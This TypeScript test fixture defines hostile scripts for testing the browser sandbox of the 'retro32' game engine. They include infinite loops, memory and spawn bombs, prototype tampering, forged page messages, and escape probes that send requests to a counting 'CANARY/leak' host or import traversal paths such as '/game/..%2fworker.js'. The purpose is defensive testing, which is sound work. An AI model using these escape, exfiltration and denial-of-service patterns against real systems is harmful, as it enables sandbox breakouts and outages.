/**
 * Hostile gameplay scripts for the browser tests (`adversarial.ts`).
 *
 * Each script is what a malicious or careless author could write. They are
 * compiled with the type check and the compile-time bans switched off
 * (`unchecked`), because those bans are advice for authors and the point here
 * is what the runtime does when code gets past them. Every script reports
 * what it observed in game variables (short text, at most 64 of them), which
 * the test reads back from the running game.
 *
 * `CANARY` is a server that counts every request it gets. A script that
 * reaches it has left the sandbox.
 */

export type Layer = 'lockdown' | 'none';

export interface HostileGame {
  /** Game id (a path segment under /game/), also the script asset id. */
  id: string;
  title: string;
  /** Script source with `CANARY` already replaced. */
  source: string;
  /** Prefabs the project declares for the script to spawn. */
  prefabs?: { id: string; name: string; components: Record<string, unknown> }[];
}

const HEADER = "import { Behavior, vars, log, world } from 'retro32';\nconst g = globalThis as any;\n";

/**
 * Second names for files outside `/game/` that still start with `/game/`: the Worker's
 * Content Security Policy matches the URL as written (`/game/` is a prefix of both), so only the
 * server can refuse them, and it must (400). `adv-escape-probes` imports them; the suite lets
 * exactly these requests reach the server and expects every import to fail.
 */
export const TRAVERSAL_IMPORTS = ['/game/..%2fworker.js', '/game/adv-escape-probes/scripts/..%2f..%2f..%2frun.js'] as const;

/** Runs `f`; records `allowed:<type>` or `blocked:<error name>` under `name`. */
const PROBES = `
const results: Record<string, string> = {};
const sync = (name: string, f: () => unknown): void => {
  try {
    const r: any = f();
    if (r && typeof r.then === 'function') r.then(undefined, () => {});
    results[name] = 'allowed:' + typeof r;
  } catch (e) { results[name] = 'blocked:' + String((e as any)?.name); }
};
const imp = (u: string): Promise<unknown> => import(u);
const later = (name: string, f: () => Promise<unknown>): void => {
  results[name] = 'pending';
  try { f().then(() => { results[name] = 'allowed'; }, (e: any) => { results[name] = 'blocked:' + String(e?.name); }); }
  catch (e) { results[name] = 'blocked:' + String((e as any)?.name); }
};
`;

export function hostileGames(canary: string): HostileGame[] {
  const games: HostileGame[] = [];
  const add = (id: string, title: string, body: string, prefabs?: HostileGame['prefabs']): void => {
    games.push({ id, title, source: `${HEADER}${body.replaceAll('CANARY_HOST', new URL(canary).host).replaceAll('CANARY', canary)}`, prefabs });
  };

  // -- Taking too long or too much ---------------------------------------------------------------------

  add('adv-loop-forever', 'an endless loop in onUpdate', `export default class extends Behavior { onUpdate() { for (;;) {} } }`);

  add(
    'adv-hang-on-import',
    'an endless loop while the script is being loaded',
    `for (;;) {}
export default class extends Behavior {}`,
  );

  add('adv-hang-on-start', 'an endless loop in onStart', `export default class extends Behavior { onStart() { for (;;) {} } }`);

  add(
    'adv-stack-overflow',
    'unbounded recursion',
    `const f = (n: number): number => f(n + 1) + 1;
export default class extends Behavior { onUpdate() { f(0); } }`,
  );

  add(
    'adv-microtask-loop',
    'a promise loop that never lets the Worker handle another message',
    `const spin = (): void => { Promise.resolve().then(spin); };
let first = true;
export default class extends Behavior { onUpdate() { if (first) { first = false; spin(); } } }`,
  );

  add(
    'adv-call-flood',
    'a hundred thousand engine calls in one step',
    `export default class extends Behavior { onUpdate() { for (let i = 0; i < 100000; i++) world.find('nobody'); } }`,
  );

  add(
    'adv-spawn-bomb',
    'spawns a thousand entities every step, forever',
    `let ok = 0, refused = 0;
export default class extends Behavior {
  onUpdate() {
    for (let i = 0; i < 1000; i++) { if (world.spawn('dot')) ok++; else refused++; }
    vars.set('ok', ok); vars.set('refused', refused);
  }
}`,
    [{ id: 'dot', name: 'Dot', components: { Transform2D: {} } }],
  );

  add(
    'adv-vars-bomb',
    'stores more game variables than allowed',
    `export default class extends Behavior { onUpdate() { for (let i = 0; i < 200; i++) vars.set('k' + i, 'v'); } }`,
  );

  add(
    'adv-log-flood',
    'writes twenty thousand long log lines in one step, every step',
    `export default class extends Behavior { onUpdate() { for (let i = 0; i < 20000; i++) log.info('line ' + i + ' ' + 'x'.repeat(2000)); vars.set('alive', 1); } }`,
  );

  add(
    'adv-alloc-bomb',
    'allocates memory in a loop until something stops it',
    `const hold: number[][] = [];
export default class extends Behavior { onUpdate() { for (let i = 0; i < 50; i++) hold.push(new Array(1000000).fill(i)); vars.set('mb', hold.length * 8); } }`,
  );

  add(
    'adv-buffer-bomb',
    'keeps typed arrays alive up to 1 GB, memory that is not in the JavaScript heap',
    `const hold: Uint8Array[] = [];
export default class extends Behavior { onUpdate() { if (hold.length >= 16) return; const b = new Uint8Array(64 * 1024 * 1024); b.fill(7); hold.push(b); vars.set('mb', hold.length * 64); } }`,
  );

  // -- Reaching out ---------------------------------------------------------------------------------------

  add(
    'adv-escape-probes',
    'tries every way out it can think of and reports what happened',
    `${PROBES}
sync('eval', () => g.eval('1 + 1'));
sync('Function', () => new Function('return 1')());
sync('asyncFunction', () => (async () => {}).constructor('return 1'));
sync('xhr', () => { const x = new g.XMLHttpRequest(); x.open('GET', 'CANARY/leak?via=xhr'); x.send(); });
sync('websocket', () => new g.WebSocket('ws://CANARY_HOST/leak'));
sync('eventsource', () => new g.EventSource('CANARY/leak?via=eventsource'));
sync('beacon', () => { if (!g.navigator.sendBeacon('CANARY/leak?via=beacon', 'x')) throw new Error('refused'); });
sync('importScripts', () => g.importScripts('CANARY/leak.js'));
sync('worker', () => new g.Worker('/off-worker.js'));
sync('sharedWorker', () => new g.SharedWorker('/off-worker.js'));
sync('broadcast', () => new g.BroadcastChannel('x'));
sync('messageChannel', () => new g.MessageChannel());
sync('indexedDB', () => g.indexedDB.open('x'));
sync('caches', () => g.caches.open('x'));
sync('locks', () => g.navigator.locks.request('x', () => {}));
sync('storage', () => g.navigator.storage.getDirectory());
sync('document', () => g.document.title);
sync('window', () => g.window.name);
sync('parent', () => g.parent.document);
sync('top', () => g.top.location.href);
sync('crypto', () => g.crypto.getRandomValues(new Uint8Array(1)));
sync('Date', () => new Date());
sync('Math_random', () => Math.random());
sync('performance', () => g.performance.now());
sync('setTimeout', () => g.setTimeout(() => {}, 0));
sync('queueMicrotask', () => g.queueMicrotask(() => {}));
sync('structuredClone', () => g.structuredClone({}));
sync('WebAssembly', () => g.WebAssembly.Module);
sync('SharedArrayBuffer', () => new g.SharedArrayBuffer(8));
sync('Atomics', () => g.Atomics.load);
sync('location', () => g.location.href);
sync('navigator', () => g.navigator.userAgent);
sync('self', () => g.self.name);
later('fetch_canary', () => g.fetch('CANARY/leak?via=fetch-async'));
later('fetch_same_origin', () => g.fetch('/leak-same-origin'));
later('import_canary', () => imp('CANARY/leak.js'));
later('import_data', () => imp('data:text/javascript,export default 1'));
later('import_off_path', () => imp('/off-path.js'));
later('import_traversal_worker', () => imp(${JSON.stringify(TRAVERSAL_IMPORTS[0])}));
later('import_traversal_deep', () => imp(${JSON.stringify(TRAVERSAL_IMPORTS[1])}));
later('import_own_path', () => imp('/game/adv-escape-probes/scripts/adv-escape-probes.js?v=99'));
later('wasm_compile', () => g.WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])));
later('blob_import', () => imp(g.URL.createObjectURL(new g.Blob(['export default 1'], { type: 'text/javascript' }))));
const chunks = (text: string, n: number): string[] => { const out: string[] = []; for (let i = 0; i < text.length; i += n) out.push(text.slice(i, i + n)); return out; };
let step = 0;
export default class extends Behavior {
  onUpdate() {
    step++;
    if (step === 1) {
      vars.set('isFrozen', Object.isFrozen(g));
      let chainClean = true;
      try {
        let depth = 0;
        for (let o = Object.getPrototypeOf(g); o && o !== Object.prototype && depth < 10; o = Object.getPrototypeOf(o), depth++) {
          if (!Object.isFrozen(o)) chainClean = false;
          for (const k of Reflect.ownKeys(o)) {
            if (typeof k !== 'string' || k === 'constructor') continue;
            // Reading an accessor on the prototype itself throws "Illegal invocation": that means it is still there.
            let value: unknown;
            try {
              value = (o as any)[k];
            } catch {
              chainClean = false;
              continue;
            }
            if (typeof value !== 'number') chainClean = false;
          }
        }
      } catch {
        chainClean = false;
      }
      vars.set('protoChain', chainClean);
      // A game holds 64 variables: 43 probe results, the two checks above, this count and up to 12 chunks of names.
      const names = Object.getOwnPropertyNames(g);
      vars.set('nameCount', names.length);
      chunks(names.join(','), 120).slice(0, 12).forEach((c, i) => vars.set('n' + i, c));
    }
    // Promises settle between steps; report them once they had time to.
    if (step === 30) {
      for (const [k, v] of Object.entries(results)) vars.set('r_' + k, v);
      vars.set('reported', 1);
    }
  }
}`,
  );

  // Played while the editor's game is stored on the runtime origin (the `edit game` rows of the suite): every way a script could
  // reach the cache that holds it, the service worker that serves it and the files themselves.
  add(
    'adv-edit-probes',
    'tries to reach the game the editor is playing: the cache that holds it, its service worker and its files',
    `${PROBES}
sync('edit_cache_open', () => g.caches.open('retro32-edit-game'));
sync('edit_cache_match', () => g.caches.match('/game/edit-coin-run/project.json'));
sync('edit_service_worker', () => g.navigator.serviceWorker.register('/sw.js'));
later('edit_fetch_project', () => g.fetch('/game/edit-coin-run/project.json'));
later('edit_fetch_script', () => g.fetch('/game/edit-coin-run/scripts/player-script.js'));
later('edit_import_project', () => imp('/game/edit-coin-run/project.json'));
later('edit_import_map', () => imp('/game/edit-coin-run/scripts/player-script.js.map'));
later('edit_import_service_worker', () => imp('/sw.js'));
later('edit_import_traversal', () => imp('/game/edit-coin-run/..%2f..%2fsw.js'));
// The one thing that works, and why it is no way out: a compiled script of the stored game is code of the person's own project,
// and importing it runs it in this same Worker, with the same lockdown and no network.
later('edit_import_stored_script', () => imp('/game/edit-coin-run/scripts/player-script.js'));
let step = 0;
export default class extends Behavior {
  onUpdate() {
    step++;
    if (step === 30) {
      for (const [k, v] of Object.entries(results)) vars.set('r_' + k, v);
      vars.set('reported', 1);
    }
  }
}`,
  );

  add(
    'adv-tamper',
    'tries to change the language and the global object',
    `${PROBES}
sync('tamper_Object_prototype', () => { (Object.prototype as any).polluted = 1; });
sync('tamper_Array_prototype', () => { (Array.prototype as any).push = () => 0; });
sync('tamper_Math', () => { (Math as any).floor = () => 0; });
sync('tamper_global', () => { g.polluted = 1; });
sync('tamper_delete', () => { delete g.Object; });
sync('tamper_defineProperty', () => { Object.defineProperty(g, 'x', { value: 1 }); });
sync('tamper_setPrototypeOf', () => { Object.setPrototypeOf(g, {}); });
sync('tamper_Function_prototype', () => { (Function.prototype as any).call = () => 0; });
sync('tamper_Promise_then', () => { (Promise.prototype as any).then = () => 0; });
sync('tamper_JSON', () => { (JSON as any).stringify = () => ''; });
sync('tamper_console', () => { g.console.log = () => 0; });
sync('tamper_retro32', () => { g.__r32.world = null; });
// The built-in iterators the host loops with, which no global names.
sync('tamper_array_iterator', () => { (Object.getPrototypeOf([][Symbol.iterator]()) as any).next = () => ({ done: true }); });
sync('tamper_map_iterator', () => { (Object.getPrototypeOf(new Map()[Symbol.iterator]()) as any).next = () => ({ done: true }); });
sync('tamper_set_iterator', () => { (Object.getPrototypeOf(new Set()[Symbol.iterator]()) as any).next = () => ({ done: true }); });
sync('tamper_string_iterator', () => { (Object.getPrototypeOf(''[Symbol.iterator]()) as any).next = () => ({ done: true }); });
sync('tamper_matchall_iterator', () => { (Object.getPrototypeOf('a'.matchAll(/a/g)) as any).next = () => ({ done: true }); });
sync('tamper_generator_prototype', () => { (Object.getPrototypeOf(Object.getPrototypeOf((function* () {})())) as any).next = () => ({ done: true }); });
sync('tamper_iterator_prototype', () => { (Object.getPrototypeOf(Object.getPrototypeOf([][Symbol.iterator]())) as any).spy = 1; });
let step = 0;
export default class extends Behavior {
  onUpdate() {
    step++;
    if (step === 1) {
      // What only exists while the engine runs a script: the objects and errors it hands out, and the classes behind them.
      const entity: any = this.entity;
      let hostError: any;
      try { (vars as any).get(5); } catch (e) { hostError = e; }
      vars.set('hostError', String(hostError?.name));
      sync('tamper_error_hasInstance', () => { Object.defineProperty(hostError.constructor, Symbol.hasInstance, { value: () => false }); });
      sync('tamper_error_class', () => { hostError.constructor.spy = 1; });
      sync('tamper_error_prototype', () => { Object.defineProperty(Object.getPrototypeOf(hostError), 'name', { value: 'Other' }); });
      sync('tamper_entity_class', () => { Object.getPrototypeOf(entity).constructor.spy = 1; });
      sync('tamper_entity_hasInstance', () => { Object.defineProperty(Object.getPrototypeOf(entity).constructor, Symbol.hasInstance, { value: () => false }); });
      sync('tamper_entity_prototype', () => { Object.defineProperty(Object.getPrototypeOf(entity), 'destroy', { value: () => 0 }); });
      sync('tamper_accessor_class', () => { Object.getPrototypeOf(entity.transform2D).constructor.spy = 1; });
      sync('tamper_accessor_prototype', () => { Object.defineProperty(Object.getPrototypeOf(entity.transform2D), 'x', { value: 1 }); });
    }
    if (step === 3) { for (const [k, v] of Object.entries(results)) vars.set('r_' + k, v); vars.set('reported', 1); }
    // The host and the other scripts must still work after all that.
    if (step > 3) {
      vars.set('after', [1, 2, 3].map((x) => x * 2).join(',') + JSON.stringify({ a: 1 }));
      const seen: unknown[] = [];
      for (const x of new Set([1, 2, 3])) seen.push(x);
      for (const [k, v] of new Map([[4, 5]])) seen.push(k + v);
      vars.set('iter', [...seen, ...'ab'].join(','));
    }
  }
}`,
  );

  add(
    'adv-close-worker',
    'closes the Worker from inside',
    `export default class extends Behavior { onUpdate() { try { g.close(); } catch (e) { vars.set('close', 'blocked:' + String((e as any)?.name)); } } }`,
  );

  // -- Talking to the page ----------------------------------------------------------------------------------

  const forge = (id: string, title: string, body: string): void =>
    add(
      id,
      title,
      `let step = 0;
export default class extends Behavior {
  onUpdate() {
    step++;
    if (step !== 3) return;
    try { ${body} vars.set('sent', 1); } catch (e) { vars.set('sent', 'blocked:' + String((e as any)?.name)); }
  }
}`,
    );
  forge('adv-forge-garbage', 'posts a string to the page', `g.postMessage('hello page');`);
  forge(
    'adv-forge-unrequested',
    'posts frame answers nobody asked for',
    `for (let i = 0; i < 10; i++) g.postMessage({ type: 'frame', seq: 900 + i, tick: 1, stepMs: 0, packetMs: 0, logs: [], droppedLogs: 0 });`,
  );
  forge(
    'adv-forge-flood',
    'posts five thousand well-formed log messages',
    `for (let i = 0; i < 5000; i++) g.postMessage({ type: 'log', logs: [], droppedLogs: 0 });`,
  );
  forge(
    'adv-forge-huge',
    'posts a ten megabyte log line',
    `g.postMessage({ type: 'log', logs: [{ level: 'info', text: 'x'.repeat(10 * 1024 * 1024) }], droppedLogs: 0 });`,
  );
  forge(
    'adv-forge-extra-keys',
    'posts a well-formed answer with an extra property',
    `g.postMessage({ type: 'log', logs: [], droppedLogs: 0, __proto__: { polluted: true }, extra: 'x' });`,
  );

  return games;
}
